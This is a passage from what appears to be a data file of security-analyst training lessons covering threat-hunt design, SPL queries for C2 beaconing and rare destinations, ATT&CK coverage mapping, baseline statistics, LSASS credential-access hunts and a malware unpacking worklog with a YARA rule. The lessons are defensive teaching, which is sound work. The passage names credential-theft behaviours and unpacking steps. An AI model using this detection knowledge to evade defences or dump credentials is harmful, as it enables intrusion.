          { name: 'sensitivity honesty (b)', meaning: 'what rate/shape the query could and could not see — the difference between absence and invisibility' },
          { name: 'the verdict phrasing', meaning: 'absence-within-bounds, explicitly not safety — the sentence stakeholders quote correctly' },
        ],
        proves: 'Zero-result hunts as rigorous coverage statements rather than false comfort',
        doesNotProve: 'Anything beyond its bounds — that is the entire point of writing the bounds',
        correlateWith: ['forwarder health records', 'the next hunt\'s sensitivity design', 'segment coverage inventory'],
      },
    ],
    interview: [
      'Structure a hunt for me: hypothesis, coverage check, method, triage, products — and why the coverage check comes before the query.',
      'A hunt returns zero results. What three bounds must the write-up state before the word "nothing" is allowed?',
      'What are the three durable products of any hunt, and what does it mean when a hunt produces none?',
    ],
    refs: [
      { label: 'SANS TaHiTI threat-hunting methodology (course materials/publications)', note: 'the hypothesis-driven hunting model this lesson implements' },
      { label: 'MITRE ATT&CK — detections/hunting guidance per technique page', note: 'the observable vocabulary that makes hypotheses concrete' },
    ],
    summary: {
      keyPoints: [
        'Hunts are experiments: written hypothesis, coverage check before query, triaged results, durable products.',
        'Every result class has a product: case → investigation, benign → baseline, gap → coverage note.',
        'Zero-result hunts state bounds: telemetry continuity, sensitivity floor, alternative channels.',
        'A hunt producing no detection, baseline, or coverage note was not a hunt.',
      ],
      next: 'Next: advanced query craft — the behavioral analytics that make these hypotheses executable at estate scale.',
    },
  },

  'l3-02': {
    intro: 'Hypotheses are only as good as the queries that execute them. L3 query craft is behavioral: rarity, stacking, sequencing, cohort comparison and frequency analysis over 30-90 day windows — the patterns that surface needle-behavior in haystack-telemetry without drowning the analyst. The problem this lesson solves: translate behavioral hypotheses into high-precision queries, tune the noise out of the first draft, and know the performance cost of what you write.',
    prereqs: ['l2-24', 'l3-05'],
    baseline: [
      { context: 'Query precision lifecycle', normal: 'First draft → noise audit (sample results against known-benign) → tuning iterations → documented final with its known blind spots', suspicious: 'Queries shipped to hunt/detection on syntax validity alone; "precision" asserted without a noise audit', note: 'The noise audit is the craft: run it, count the benign shapes, tune or document them before anything deploys' },
      { context: 'Window selection', normal: '30-90d windows for baselines (covers monthly cycles); minutes-hours for burst detection — window matches the behavior\'s natural period', suspicious: '24h windows for rarity claims (weekday/weekend blind); all-time windows for burst detection (meaningless)', note: 'The window IS the baseline: choose it to contain the behavior\'s legitimate rhythm or the query lies by omission' },
      { context: 'Performance awareness', normal: 'Field-projected, time-bounded, aggregation-first queries; cost estimated before estate-wide execution', suspicious: 'regex-over-raw-event across all time; nested subqueries that explode on join; "it timed out, must be a big finding"', note: 'A timeout is a query-design failure, not evidence of compromise — and in licensed SIEMs, an expensive one' },
    ],
    evidence: [
      {
        label: 'The stacking pattern — from hypothesis to tuned query', source: 'Hunt query development (synthetic training data)',
        kind: 'query',
        content: `HYPOTHESIS: compromised hosts show rare-destination
concentration (their C2) absent from peer-group baselines.

DRAFT 1 (the concept):
  index=net | stats count by src_ip, dest_ip
  | rare-challenge: "rare" needs a PEER comparison — what is
  rare for a sales workstation is Tuesday for a build server.

DRAFT 2 (peer-group stacking — the pattern):
  index=net earliest=-30d
  | eval peer_group = lookup_asset_role(src_ip)
  | stats dc(src_ip) as hosts_seen, count as conns
      by peer_group, dest_ip, dest_port
  | where hosts_seen <= 2          <- seen by <=2 hosts in
                                    the whole peer group
    AND conns >= 20                <- but persistently
  | join dest_ip [ | inputlookup known_dests.csv
      | fields dest_ip ] subsearch=false   <- exclude known

NOISE AUDIT (the craft step):
  top-20 result rows: 11 = vendor update servers seen by
  only "field-laptop" peers (legit niche software); 3 =
  misclassified assets in the CMDB (wrong peer group);
  6 = genuinely interesting (2 escalated, 4 tuned further)

TUNING: add per-dest vendor classification join; require
  conns >= 20 AND duration_span > 1d (persistence, not
  one-off)
FINAL: deployed as scheduled hunt (weekly) with the noise
  profile documented: expected ~15 results, ~10 auto-
  triaged benign by the vendor join.`,
        fields: [
          { name: 'peer-group stacking (dc(src_ip) by group)', meaning: 'rarity defined against comparable hosts — the pattern that makes rarity meaningful' },
          { name: 'the noise audit rows', meaning: '11 vendor-niche + 3 CMDB-errors + 6 interesting: the honest census that tuning addresses' },
          { name: 'documented noise profile', meaning: 'the deployed query ships with its expected result profile — future readers know what deviation looks like' },
        ],
        proves: 'The drafting-to-deployment lifecycle with the noise audit as the gate',
        doesNotProve: 'That the tuned query catches all C2 — it catches the hypothesized shape (rare+persistent); other shapes need other hunts',
        correlateWith: ['asset role lookup quality (CMDB!)', 'known-destinations list maintenance', 'the weekly hunt schedule'],
      },
      {
        label: 'The frequency-analysis pattern — periodicity as a signal', source: 'Hunt query development (synthetic training data)',
        kind: 'query',
        content: `HYPOTHESIS: C2 check-ins produce periodic traffic that
business traffic does not (the L1 beaconing lesson, made
executable).

QUERY (SPL, periodicity via time-gaps):
  index=net src=10.10.24.0/24 dest_port=443 earliest=-7d
  | stats list(_time) as times by src_ip, dest_ip
  | eval gaps = mvmap(times, ...delta-to-previous...)
  | eval gap_stdev = stdev(gaps), gap_mean = avg(gaps)
  | eval periodicity = 1 - (gap_stdev / gap_mean)   [-]
  | where periodicity > 0.85        <- machine-regular
    AND gap_count >= 50             <- enough samples
  | sort - periodicity

READING THE OUTPUT:
  periodicity 0.97, gap_mean 720s: the 12-min C2 (caught)
  periodicity 0.94, gap_mean 86400s: a daily 02:00 job —
    LEGITIMATE, baseline-recorded (monitoring agent)
  periodicity 0.91, gap_mean 6h: license check — benign

THE LESSON IN THE OUTPUT: periodicity is necessary, not
sufficient — the benign rows prove it. The pattern earns its
place combined with destination-rarity (previous query) and
process attribution (endpoint join), not alone.

PERFORMANCE NOTE: the mvmap/gap math is expensive; this runs
weekly on 7-day windows (~40M events) rather than real-time.
Behavioral periodicity hunting is batch science, not
streaming — design accordingly.`,
        fields: [
          { name: 'the periodicity formula', meaning: '1 - (stdev/mean) of inter-arrival gaps: near-1 = metronomic; the mathematical beaconing test' },
          { name: 'the benign rows in the output', meaning: 'jobs and license checks are ALSO periodic — the query\'s own output teaches its insufficiency' },
          { name: 'the performance note', meaning: 'cost-aware design: expensive analytics run batched on bounded windows, and that is fine — hunting is not streaming' },
        ],
        proves: 'Periodicity made executable and its necessary-not-sufficient status demonstrated in the output itself',
        doesNotProve: 'That low periodicity means safe — randomized-jitter C2 exists precisely to defeat this; layered patterns respond',
        correlateWith: ['destination-rarity stacking (the previous artifact)', 'process attribution joins', 'the batch schedule'],
      },
    ],
    interview: [
      'Walk me through query development: draft, noise audit, tuning — and what ships with the final query besides the syntax.',
      'Why does rarity need peer-group stacking? Give the build-server counterexample.',
      'Periodicity analysis: the formula, the benign lookalikes, and why it is necessary but not sufficient.',
    ],
    refs: [
      { label: 'Splunk Search Reference / Microsoft KQL docs — statistical and window functions', note: 'the mechanics for the patterns' },
      { label: 'RITA documentation (Active Countermeasures) — beaconing-score design notes', note: 'production-grade periodicity scoring, publicly documented' },
    ],
    summary: {
      keyPoints: [
        'Behavioral patterns: stacking (rarity vs peer group), periodicity (gap statistics), sequencing, cohort comparison.',
        'The noise audit gates deployment: sample, classify benign shapes, tune or document them.',
        'Windows match the behavior\'s natural period; rarity claims need 30d+, bursts need minutes.',
        'Expensive behavioral analytics run batched on bounded windows — that is correct design, not compromise.',
      ],
      next: 'Next: ATT&CK Navigator and coverage mapping — the gap analysis that targets your next hundred hunts and detections.',
    },
  },

  'l3-17': {
    intro: 'Coverage mapping is where hunting strategy meets resource allocation: which techniques does the estate actually detect, which are partially covered, which are dark — and what does the adversary population say we should cover next. The problem this lesson solves: build and maintain a coverage heatmap that combines detection inventory, telemetry reality and threat intelligence, then convert gaps into a prioritized backlog that survives budget scrutiny.',
    prereqs: ['l2-04', 'l3-05'],
    baseline: [
      { context: 'Coverage claims', normal: 'Every claimed technique maps to a tested detection with its data-source requirements verified present', suspicious: 'Coverage from rule metadata alone (a rule tagged T1059 that has never fired correctly = "covered"); matrix screenshots as strategy', note: 'Claimed-but-untested coverage is worse than known gaps — it misdirects investment and creates false comfort' },
      { context: 'Telemetry-vs-detection layers', normal: 'Coverage tracked at two layers: can we SEE the technique (telemetry) and do we ALERT on it (detection)', suspicious: 'Merging the layers in reporting — "we log process creation" presented as "we detect malicious execution"', note: 'Two-layer tracking exposes the cheap wins: telemetry-present-but-no-detection gaps are the fastest coverage wins that exist' },
      { context: 'Prioritization inputs', normal: 'Gap rank = threat prevalence (what adversaries actually use) × estate exposure × data availability', suspicious: 'Backlog ordered by ease alone, or by novelty/prestige techniques; threat-prevalence data never consulted', note: 'The mapping exercise is meaningless without the adversary layer: cover what THEY use, weighted by what YOU expose' },
    ],
    evidence: [
      {
        label: 'The two-layer coverage heatmap, built honestly', source: 'Detection program records (synthetic training data)',
        kind: 'other',
        content: `COVERAGE HEATMAP — excerpt (finance-targeting adversary
profile; current ATT&CK version) [SYNTHETIC DATA]

TECHNIQUE                        TELEMETRY   DETECTION   NOTES
T1566.002 phishing link          partial     yes         mail+proxy;
                                                           gateway sees links
T1078 valid accounts             yes         partial     sign-in logs full;
                                                           only new-ASN alert
T1114 mail collection (rules)    yes         NO  ←GAP-1   audit collected;
                                                           no alert exists
T1059.001 powershell             yes         yes         strong chain rules
T1547.001 run-key persistence    yes         yes         blocked+tuned
T1021 remote services (SMB etc.) yes         partial     network-level only;
                                                           no identity context
T1003 OS cred dump               partial     partial     Sysmon 10 covers
                                                           lsass access; no
                                                           coverage for other
                                                           targets ←GAP-2
T1567 exfil over web service     partial     weak ←GAP-3  proxy volume only;
                                                           no destination
                                                           intelligence join

THE TWO CHEAP WINS THE LAYERS EXPOSE:
  GAP-1 (T1114): telemetry EXISTS, detection does not ->
    one query-detection project, days of work.
  GAP-3 (T1567): partial telemetry (proxy) exists; joining
    destination intel + volume baseline upgrades "weak" ->
    medium project.
THE EXPENSIVE ONE:
  GAP-2 (T1003): telemetry partial — new sensor config
    (Sysmon 10 target expansion) BEFORE detection work.

PRIORITIZED OUTPUT (with the inputs shown):
  1. GAP-1: threat-prevalence HIGH (finance campaigns),
     exposure HIGH, cost LOW
  2. GAP-3: prevalence HIGH, exposure HIGH, cost MEDIUM
  3. GAP-2: prevalence HIGH, exposure MEDIUM, cost HIGH
     (sensor work first)`,
        fields: [
          { name: 'the two columns (telemetry/detection)', meaning: 'the layer separation: "can see" vs "do alert" — GAP-1 exists only because the layers are distinct' },
          { name: 'notes column', meaning: 'coverage nuance lives here: partial reasons, verification dates, the rule names behind "yes"' },
          { name: 'the prioritization arithmetic', meaning: 'prevalence × exposure × cost, shown — the backlog defends itself in budget review' },
        ],
        proves: 'Coverage analysis that converts into a defensible, ranked engineering backlog',
        doesNotProve: 'That the map is complete — it is bounded by the adversary profile chosen; a different profile re-ranks it (which is the point of profiles)',
        correlateWith: ['the detection inventory with test results', 'threat-prevalence data (ATT&CK statistics, CTI)', 'the sensor-config roadmap'],
      },
      {
        label: 'Verification — the purple-team proof of coverage claims', source: 'Purple-team exercise record (synthetic training data)',
        kind: 'other',
        content: `PURPLE VALIDATION RUN — coverage claims under test
(scope: 12 techniques claimed "covered") [SYNTHETIC]

METHOD: atomic tests per technique (safe, controlled,
scheduled); success = correct alert fires with correct
attribution to the test activity.

RESULTS:
  9/12 fired as claimed (detection verified, timing recorded)
  2/12 fired LATE (>15 min: scheduled-search latency, not
    real-time — coverage downgraded to "partial, 15m delay")
  1/12 did NOT fire at all: the T1021 claim. Root cause:
    the rule queried a network index whose sensor had been
    decommissioned in the estate migration — the detection
    was healthy against telemetry that no longer existed.

THE FINDING THAT JUSTIFIES THE ENTIRE EXERCISE:
  the T1021 failure was invisible to every report and every
  dashboard — the rule existed, was enabled, and pointed at
  silence. Only execution proved the coverage claim false.

OUTPUTS:
  - heatmap updated: 12 verified -> 9 full + 2 partial + 1
    removed (repair before re-claim)
  - T1021 repair ticket: re-point rule at current telemetry
  - re-validation scheduled post-repair
  - program change: "covered" now REQUIRES a validation date
    within 12 months, else it reverts to "claimed"`,
        fields: [
          { name: 'the 9/2/1 split', meaning: 'verified / latency-degraded / false-claim — the three possible fates of a coverage assertion under test' },
          { name: 'the T1021 root cause', meaning: 'the quiet killer: healthy rules pointed at dead telemetry — dashboards cannot see this, execution can' },
          { name: 'the program change', meaning: 'coverage claims now expire without re-validation: the institutional memory of this exercise' },
        ],
        proves: 'Coverage is a claim about the future that only execution verifies — and the process that keeps claims honest',
        doesNotProve: 'That validated coverage stays valid — estate drift (the decommissioned sensor) erodes it; hence the 12-month expiry',
        correlateWith: ['the coverage heatmap (updated)', 'the estate/sensor inventory', 'the 12-month validation calendar'],
      },
    ],
    interview: [
      'Why track telemetry and detection as separate coverage layers? Give the cheap-win example this enables.',
      'A rule is enabled, healthy, and provides zero coverage. How is that possible, and what detects it?',
      'Rank three gaps for me: prevalence, exposure, cost — show your arithmetic.',
    ],
    refs: [
      { label: 'MITRE ATT&CK Navigator (documentation and the public layer format)', note: 'the tooling for the heatmap; layers are data, discipline makes them strategy' },
      { label: 'MITRE ATT&CK evaluations (public evaluations program)', note: 'how the industry tests detection claims — the precedent for your own validation runs' },
    ],
    summary: {
      keyPoints: [
        'Two-layer coverage: telemetry (can we see) and detection (do we alert) — tracked separately, reported separately.',
        'Gaps rank by threat prevalence × estate exposure × cost; the arithmetic ships with the backlog.',
        'Coverage claims require validation dates; execution is the only proof (rules can point at dead telemetry silently).',
        'Telemetry-present-but-no-detection gaps are the fastest wins — the heatmap exists to find them.',
      ],
      next: 'Next: hunt data science — the baselines, rarity math and anomaly detection that power these programs without a statistics degree.',
    },
  },

  'l3-18': {
    intro: 'Serious hunting eventually becomes statistics: per-entity baselines, rarity scoring, deviation measures and simple anomaly models — applied with the analyst\'s most important skill being knowing when the math lies. The problem this lesson solves: build defensible baselines, apply deviation and rarity measures correctly, interpret distributions like an analyst (not a textbook), and communicate statistical findings with honest uncertainty.',
    prereqs: ['l3-02', 'l3-17'],
    baseline: [
      { context: 'Baseline construction', normal: '30-90d windows, per-entity (host/user/peer-group), seasonality checked (weekday/weekend, monthly cycles)', suspicious: 'Global averages as baselines (the build-server vs kiosk collapse); 7-day windows for monthly rhythms; baselines never refreshed', note: 'A baseline is a model of NORMAL with a refresh date and a seasonality check — not a number someone remembered' },
      { context: 'Anomaly thresholds', normal: 'Thresholds set from the distribution (percentiles) and tuned against sampled benign; false-positive budget stated', suspicious: 'Round-number thresholds (">5 std devs!") without distribution inspection; thresholds tuned until the interesting result disappears', note: 'Inspect the distribution FIRST (long-tail vs bimodal), then choose the threshold, then document the expected alert volume it implies' },
      { context: 'Statistical claims in reports', normal: 'Findings state the measure, the window, the baseline population and the effect size with uncertainty', suspicious: '"Statistically anomalous" without the measure; averages of long-tailed distributions presented as typical; single-point anomalies escalated as campaigns', note: 'The report carries the numbers that earned the claim — a z-score without its population is a rhetorical device' },
    ],
    evidence: [
      {
        label: 'A defensible baseline, built and documented', source: 'Hunt analytics notebook (synthetic training data)',
        kind: 'other',
        content: `BASELINE: outbound bytes per workstation per day
population: sales workstations (n=214), homogeneous role
window: 90 days [refresh: quarterly]

STEP 1 — distribution inspection (BEFORE any threshold):
  median 180 MB/day; p90 620 MB; p99 1.9 GB; max 4.1 GB
  shape: strong right skew (log-normal-ish), NOT gaussian —
  the p99/max tail = project-sync days, verified by sampling

STEP 2 — seasonality check:
  weekday vs weekend: 3.4x ratio (weekend quiet) ->
  baselines computed PER DAY-TYPE or the weekend flags
  everything
  end-of-quarter: 2.1x month-end spike -> month-position
  noted as a conditioning variable

STEP 3 — the model:
  baseline(entity, day-type) = median + IQR over the 90d
  window for that entity's peer group
  flag = value > p99.5 of peer distribution AND > 3x the
  entity's own 90d median  (two conditions: peer-rare AND
  self-deviant — the AND prevents one-sided false flags)

STEP 4 — the false-positive budget:
  expected flags: ~1.1/day across 214 hosts (p99.5 of
  everything is, by construction, ~0.5% of days) -> sampled:
  ~80% are project-sync benign -> ~1 analyst-triage item/day
  ACCEPTED BUDGET, stated at deployment

DOCUMENTED BLIND SPOTS:
  - gradual exfil (2x median daily, forever) sits UNDER this
    model by design -> covered by trend hunting, not anomaly
  - new entities <14d history lack self-baselines -> handled
    by peer-group condition only`,
        fields: [
          { name: 'STEP 1 distribution inspection', meaning: 'know the shape before the math: right-skew means medians/percentiles, never means/std-devs' },
          { name: 'the AND-condition design', meaning: 'peer-rare AND self-deviant: two-sided anomaly logic that suppresses one-sided false flags' },
          { name: 'the FP budget', meaning: 'expected alert volume stated at deployment — the operational contract of the analytics' },
          { name: 'DOCUMENTED BLIND SPOTS', meaning: 'what the model cannot see (gradual drift), stated with the compensating control' },
        ],
        proves: 'Baseline construction as a documented model: distribution, seasonality, conditions, budget, blind spots',
        doesNotProve: 'That the baseline captures "normal" completely — it captures the defined population over the window; the blind-spots section is where honesty lives',
        correlateWith: ['the sampled benign classifications', 'trend-hunting analytics (the blind-spot complement)', 'quarterly refresh calendar'],
      },
      {
        label: 'When the math lies — the interpretation traps', source: 'Hunt analytics review (synthetic training data)',
        kind: 'other',
        content: `FOUR TRAPS, each with a real-shape example (synthetic):

TRAP 1 — AVERAGING A LONG TAIL:
  "Average workstation egress: 410 MB/day" (mean of the
  skewed distribution above). REALITY: the median host does
  180 MB; the mean is dragged by sync-days. Decisions made
  on the mean mistune EVERYTHING.
  FIX: report median + percentiles; means only for symmetric
  distributions you have inspected.

TRAP 2 — BASELINE POLLUTION:
  A credential-theft case slowly ramped upload volume over
  30 days; the "baseline" (which included those days) rose
  to meet the attack. The anomaly score NEVER fired.
  FIX: robust statistics (median-based), known-compromised
  entities excluded from baseline windows, and trend hunts
  (rate-of-change) alongside level hunts.

TRAP 3 — SURVIVORSHIP IN THE POPULATION:
  "No peer-group anomalies among sales hosts" — computed
  over hosts WITH 90d of telemetry. The 11 newly-imaged
  hosts (no history) were silently absent from the
  population AND from the coverage.
  FIX: population census with the absent-n counted and
  reported: "analyzed 203 of 214; 11 ineligible (age)".

TRAP 4 — SIGNIFICANCE THEATER:
  "Upload anomaly at 4.2 sigma, p<0.0001!" — computed
  against a gaussian assumption the distribution violates
  (Trap 1). The sigma number is theater; the flag was real
  but the number misleads.
  FIX: state the measure honestly: "exceeds the entity's
  p99.5 and 3x its median — the two operational conditions;
  gaussian sigma not applicable (right-skewed)."`,
        fields: [
          { name: 'Trap 2 (baseline pollution)', meaning: 'the nastiest: the attack joins the baseline and the math goes blind — robust stats + exclusions + trend hunts respond' },
          { name: 'Trap 3 (survivorship)', meaning: 'the absent-n census: populations must report who they could NOT analyze' },
          { name: 'Trap 4 (significance theater)', meaning: 'imported statistical vocabulary applied to violated assumptions — confidence decoration' },
        ],
        proves: 'The interpretation discipline: every statistical claim inspected for the shape it assumes and the population it covers',
        doesNotProve: 'That avoiding these traps makes analytics conclusive — it makes them honest; conclusions still need investigative follow-through',
        correlateWith: ['distribution plots (before every threshold)', 'known-compromised exclusion lists', 'population census reports'],
      },
    ],
    interview: [
      'Build me a baseline properly: the steps, the two-sided anomaly condition, and the false-positive budget.',
      'What is baseline pollution and what three defenses respond to it?',
      'Why is "4.2 sigma, p<0.0001" potentially meaningless on network-volume data?',
    ],
    refs: [
      { label: 'Hyndman & Athanasopoulos — Forecasting: Principles and Practice (seasonality, robust statistics chapters; free online text)', note: 'practitioner-grade statistics without the academic overhead' },
      { label: 'NIST Engineering Statistics Handbook (public)', note: 'distribution fundamentals from a standards body' },
    ],
    summary: {
      keyPoints: [
        'Baselines are documented models: distribution shape, seasonality, per-entity conditions, FP budget, blind spots.',
        'Two-sided anomaly conditions (peer-rare AND self-deviant) beat single-sided thresholds.',
        'The four traps: averaged long tails, polluted baselines, survivorship, significance theater — each with named fixes.',
        'Statistical claims ship with measure, window, population and effect size — or they do not ship.',
      ],
      next: 'Next: advanced endpoint hunting — process chains, persistence and credential-access behaviors at estate scale.',
    },
  },

  'l3-13': {
    intro: 'Endpoint hunting at L3 means searching process genealogies, persistence footprints and credential-access behaviors across thousands of hosts — finding the one chain that does not belong. The problem this lesson solves: design endpoint hunts that combine lineage patterns, rarity and timing against the persistence and credential-access catalogs you already know, with queries that survive contact with a 4-million-event-per-day process index.',
    prereqs: ['l2-01', 'l2-13', 'l3-02'],
    baseline: [
      { context: 'Process-lineage shapes', normal: 'Estate-stable lineage patterns per role (office apps spawn documents; services spawn their workers)', suspicious: 'Cross-family lineages (office → interpreter → signed-proxy), orphans whose parents died young, and self-spawning chains', note: 'Lineage baselines are per software-standard: the estate\'s office suite version decides what "normal" looks like — the fleet inventory feeds the hunt' },
      { context: 'Persistence hunting', normal: 'Autostart surface changes clustered around software-deployment windows (SCCM/Intune rhythms)', suspicious: 'Autostart writes from user-session processes outside deployment windows; persistence in classes deployment tools never touch (WMI subscriptions)', note: 'The deployment calendar is a hunt input: changes outside it are the query condition, not the alert trigger' },
      { context: 'Credential-access hunting', normal: 'Legitimate credential-tooling (password managers, some remote-support) touching credential stores in expected patterns', suspicious: 'LSASS access from processes with no helpdesk lineage; SAM/SYSTEM hive reads; credential-manager exports; Kerberos ticket manipulation outside DC context', note: 'Credential-access hunts carry the highest FP-per-true-positive load — expect deep benign knowledge before any detection ships' },
    ],
    evidence: [
      {
        label: 'The lineage-anomaly hunt, executable', source: 'Hunt query development (synthetic training data)',
        kind: 'query',
        content: `HUNT H-2026-21 — "cross-family execution chains"
HYPOTHESIS: malicious execution manifests as lineage edges
that legitimate software rarely produces.

THE EDGE TABLE (hunt input — built from 30d of estate data):
  parent family -> child family: count across estate
  office-suite -> interpreter:           14  (macro-enabled
    docs exist legitimately — small but nonzero!)
  office-suite -> signed-proxy (rundll32 etc.): 2  ← the
    interesting edges; both sampled: one = legacy template
    (benign, documented), one = the INC-2262 chain (known)
  browser -> archive-extract-then-execute: 3 ← sampled:
    user-initiated installs (benign pattern documented:
    preceded by visible download + UI process)
  email-client -> interpreter:            0  ← ANY future
    occurrence is estate-novel by construction

QUERY (the hunt = the table, refreshed weekly):
  index=endpoint EventCode=1 earliest=-7d
  | lookup lineage_edges parent_family, child_family
  | where edge_count_30d <= 3      <- estate-rare edges
    OR edge_count_30d IS NULL      <- estate-novel edges
  | exclude documented_benign (lookup)
  | table _time, host, parent, child, cmdline

NOISE PROFILE (post-audit): ~6 results/week; 5 auto-triaged
by the benign-edges lookup; ~1 manual review.

WHY THIS BEATS SIGNATURES: the edge table is derived from
the estate itself — new software changes the baseline
naturally, and the hunt needs no knowledge of WHICH malware;
only WHICH RELATIONSHIPS are rare.`,
        fields: [
          { name: 'the edge table concept', meaning: 'lineage frequency as data: (parent-family, child-family) counts over 30d become the rarity reference' },
          { name: 'documented_benign lookup', meaning: 'the audited benign edges (legacy templates, user installs) — each with its sampled story' },
          { name: 'the WHY line', meaning: 'self-derived baselines adapt to estate changes — the maintainability argument for behavioral hunting' },
        ],
        proves: 'Lineage anomaly hunting as a maintainable weekly program with a known noise profile',
        doesNotProve: 'Coverage of same-family abuse (interpreter → interpreter) — the edge table covers cross-family rarity; depth needs argument-level patterns',
        correlateWith: ['the fleet software inventory (family definitions)', 'the benign-edges lookup maintenance', 'argument-level hunts (next iteration)'],
      },
      {
        label: 'The credential-access hunt — precision through benign mastery', source: 'Hunt program records (synthetic training data)',
        kind: 'query',
        content: `HUNT H-2026-23 — "LSASS access outside legitimate tooling"
FIRST ATTEMPT (the naive version, kept for the lesson):
  Sysmon EID 10 where TargetImage endswith lsass.exe
  -> 41,000 events/day. Useless as written: every legit
  credential consumer touches LSASS.

THE BENIGN MASTERY STEP (what the 41k actually were):
  sampled + classified: AV engines (38%), remote-support
  tool (12%), password-manager browser integration (9%),
  Windows internals (credential UI etc.) (31%), monitoring
  agents (6%), unclassified remainder (4%)

THE REFINED HUNT (rarity WITHIN the access, not the access):
  EID 10, TargetImage lsass.exe
  | where GrantedAccess matches known-benign-mask-set == false
     (the benign tools use documented access patterns)
  | where SourceImage NOT IN (signed AV/support/pw-mgr set)
  | stats dc(host) by SourceImage, GrantedAccess
  | where dc(host) <= 3        <- rare across estate
  -> 2-5 events/WEEK. Manageable, and:

RESULT CYCLE 1: one hit — "svchost.exe -k appinfo" with an
  unusual access mask on 2 hosts. Investigation: UAC elevation
  behavior, benign but undocumented in our mask set -> mask
  set updated (benign knowledge grew).
RESULT CYCLE 3: one hit — unsigned DLL loaded into a
  credential-handling service on one host -> CASE (injected
  credential interceptor; joined the campaign cluster).

THE PATTERN THIS TEACHES: precision in credential-access
hunting comes from ENUMERATING THE BENIGN, not from tighter
malware definitions. The benign census is the detection.`,
        fields: [
          { name: 'the 41k lesson', meaning: 'the raw signal is everything touching LSASS; the hunt is only as good as its benign classification' },
          { name: 'mask-set + signer-set filters', meaning: 'benign tooling documented by access pattern AND by signed identity — the two-axis exclusion' },
          { name: 'RESULT cycles', meaning: 'the benign set growing (appinfo mask) AND the real catch (injected interceptor) — both are hunt successes' },
        ],
        proves: 'Credential-access hunting as benign-mastery: the census of legitimate access IS the detection logic',
        doesNotProve: 'That the mask-set is complete — it grows exactly when unknown-benign appears; incompleteness surfaces as reviewable rare events',
        correlateWith: ['the benign census documentation', 'the signed-tool inventory', 'the campaign cluster for the case output'],
      },
    ],
    interview: [
      'Explain the lineage edge-table approach — why is it more maintainable than per-malware signatures?',
      'Your first LSASS query returns 41,000 events a day. Walk me through what you do next.',
      'Why does credential-access hunting improve when you find a new benign pattern?',
    ],
    refs: [
      { label: 'Sysmon event ID 10 (ProcessAccess) documentation; Microsoft LSASS access-mask references (Microsoft Learn)', note: 'the field semantics the mask-set builds on' },
      { label: 'MITRE ATT&CK — OS Credential Dumping technique family (sub-technique pages with per-target telemetry)', note: 'the behavior taxonomy this hunt iterates over' },
    ],
    summary: {
      keyPoints: [
        'Lineage rarity: (parent-family, child-family) edge counts over estate windows; self-derived baselines adapt to fleet changes.',
        'Persistence hunts condition on the deployment calendar; changes outside it are the signal.',
        'Credential-access precision = benign mastery: enumerate legitimate access (signers + masks), hunt the residual rarity.',
        'Benign discoveries are hunt outputs: the documented-benign set grows and the noise profile shrinks.',
      ],
      next: 'Next: advanced malware analysis — the depth tier where L3 opens the binary itself.',
    },
  },

  'l3-04': {
    intro: 'L3 malware analysis goes beyond triage into the binary itself: unpacking, deobfuscation, configuration and capability analysis, and understanding evasion internals — enough to answer case questions that sandboxes cannot. The problem this lesson solves: take a packed/obfuscated sample from interesting case to understood capability: choose static vs dynamic paths, work through common packers, extract configs and C2 protocols, and document findings at the standard a reverse engineer or CTI team can build on.',
    prereqs: ['l2-06', 'l2-22'],
    baseline: [
      { context: 'Analysis path selection', normal: 'Static-first for identification; dynamic for behavior; debugger/sandbox-hybrid for packed or evasive samples — chosen per question', suspicious: 'Full manual RE of everything (weeks per sample, questions unbounded); or dynamic-only on environment-aware samples that refuse to perform', note: 'The question selects the depth: "what C2" → config; "what data did it touch" → dynamic; "how does it evade" → static internals' },
      { context: 'Packed/obfuscated samples', normal: 'Common packers identified by signatures/entropy; unpacking via sandbox auto-unpack or debugger dump-at-OEP', suspicious: 'Giving up at "it is packed"; or claiming capability from the packer layer\'s imports (the packer\'s, not the payload\'s)', note: 'The packer is the coat: capability claims require the code that runs AFTER unpacking — imports at the packer layer mislead' },
      { context: 'Findings handoff quality', normal: 'Reports include IOCs, config, behavior, capability maps, and reconstruction notes another analyst can reproduce', suspicious: 'Findings like "it looked like a RAT" with no artifacts; screenshots without methodology; unverifiable YARA from guessed strings', note: 'L3 RE output is a reproducible analysis record — hashes, offsets, commands, and the reasoning at each step' },
    ],
    evidence: [
      {
        label: 'The unpacking workflow — one sample, documented', source: 'Malware analysis worklog (synthetic training data)',
        kind: 'forensic',
        content: `SAMPLE: stage2.bin (SHA256 ab12...; 340 KB; from INC-2299)
INITIAL READ: PE32, high-entropy sections (.text 7.9 bits/byte
entropy), imports = LoadLibrary/GetProcAddress only, section
name ".UPX0" style but nonstandard -> custom/modified packer.

PATH DECISION: config extraction required (case question:
C2 list for estate-wide hunting) -> dynamic unpacking chosen
(faster than static unpack-script reverse for a one-off).

DYNAMIC UNPACK (sandbox with debugger attach):
 1. run to first OEP-heuristic: section permissions flip
    (RX -> RWX -> RX transition = self-modifying decode)
 2. dump process memory at post-flip breakpoint
 3. rebuild imports against the dump (scylla-class tooling)
 4. result: unpacked.bin (SHA256 cd34...) — 210 KB, entropy
    6.1, REAL import set now visible:
    WinHTTP stack, crypto APIs, thread injection set

POST-UNPACK FINDINGS (the case-relevant payload truth):
  C2 config (plaintext-in-body, offset 0x8F120):
    203.0.113.99:443, 198.51.100.44:8080, retry 300s
    (matches the config from the L2 triage loader — SAME
    operator toolchain, payload confirms)
  capability strings + API cross-refs: file enumerate,
    upload, screenshot (GDI), cmd exec (CreateProcess)
  PERSISTENCE: none in payload (loader-dependent — matches
    the observed architecture)

YARA (from the real payload, not the packer):
  rule Stage2_Loader_Payload {
    strings: $cfg = "203.0.113" wide ascii  // config format
             $api = { 6A 00 68 ?? ?? ?? ?? E8 } // import
                    // thunk pattern at unpacked OEP
    condition: all of them and uint16(0) == 0x5A4D
  }
  (validated: matches this family's 3 related samples,
  0 false positives against the clean corpus)`,
        fields: [
          { name: 'PATH DECISION', meaning: 'the question (C2 list) selected the method (dynamic unpack) — analysis serves the case, not curiosity' },
          { name: 'the section-permission flip', meaning: 'the OEP heuristic: self-modifying code announces the unpacking moment' },
          { name: 'REAL import set', meaning: 'the post-unpack imports are the capability evidence; the packer-layer imports were a coat' },
          { name: 'validated YARA', meaning: 'rules built on the unpacked truth, tested against corpus — the reproducibility standard' },
        ],
        proves: 'The unpacking workflow documented to reproduction standard: decisions, breakpoints, findings, validated outputs',
        doesNotProve: 'Full capability coverage — static+dynamic answer stated questions; unasked capabilities may exist (the report says what was examined)',
        correlateWith: ['the case\'s network evidence (C2 confirmation)', 'the family corpus for YARA validation', 'CTI handoff for the config'],
